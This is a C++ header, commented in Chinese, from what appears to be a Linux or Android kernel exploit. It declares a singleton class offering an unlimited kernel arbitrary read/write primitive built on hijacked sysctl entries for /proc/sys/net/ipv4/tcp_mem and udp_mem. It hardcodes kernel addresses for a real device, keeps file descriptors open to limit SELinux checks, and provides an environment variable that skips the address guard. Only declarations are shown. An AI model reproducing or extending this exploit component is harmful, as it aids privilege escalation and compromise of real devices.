//构造后不耗槽、无限次零寄生读写原语
#pragma once
#include "../prim/prim.h"

class Print;

class Prim2 {
public:
    static Prim2& getInstance() {
        static Prim2 instance;
        return instance;
    }
    Prim2(const Prim2&) = delete;
    Prim2& operator=(const Prim2&) = delete;
    Prim2(Prim2&&) = delete;
    Prim2& operator=(Prim2&&) = delete;
    //读写原语
    //都是运行时值，调用者需确保addr8字节对齐，否则崩溃
    void read_rt(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, bool quiet = false);
    //都是运行时值，调用者需确保addr8字节对齐，否则崩溃
    void write_rt(unsigned long addr, unsigned long val, bool quiet = false);
private:
    Prim2();
    ~Prim2();
    void check_addr(unsigned long addr);//可通过环境变量SKIP_ADDR_GUARD = 1跳过
    void write_rt_nolock(unsigned long addr, unsigned long val, Print &print, bool quiet = false);//用于read_link和write_link内部，避免read_link持锁调用write_link又持同一把锁
    //运行期间一直打开fd，尽量减少SELinux检查（每次触发原语，只剩write()检查）
    int fd_tcpmem_data = -1, fd_udpmem_data = -1;
    std::mutex rw_mtx{};//读写原语必须是原子操作
};

//真机地址，qemu靶场不适用！
inline unsigned long LINK_UDPMEM_DATA = 0xffffff800b6e0b50;//udp_mem表项里 .data 字段的地址
inline unsigned long LINK_UDPMEM_VAR = 0xffffff800b418fb0;//sysctl_udp_mem，即上面那个字段里存的指针值
constexpr char* PATH_TCP = (char*)"/proc/sys/net/ipv4/tcp_mem";
constexpr char* PATH_UDP = (char*)"/proc/sys/net/ipv4/udp_mem";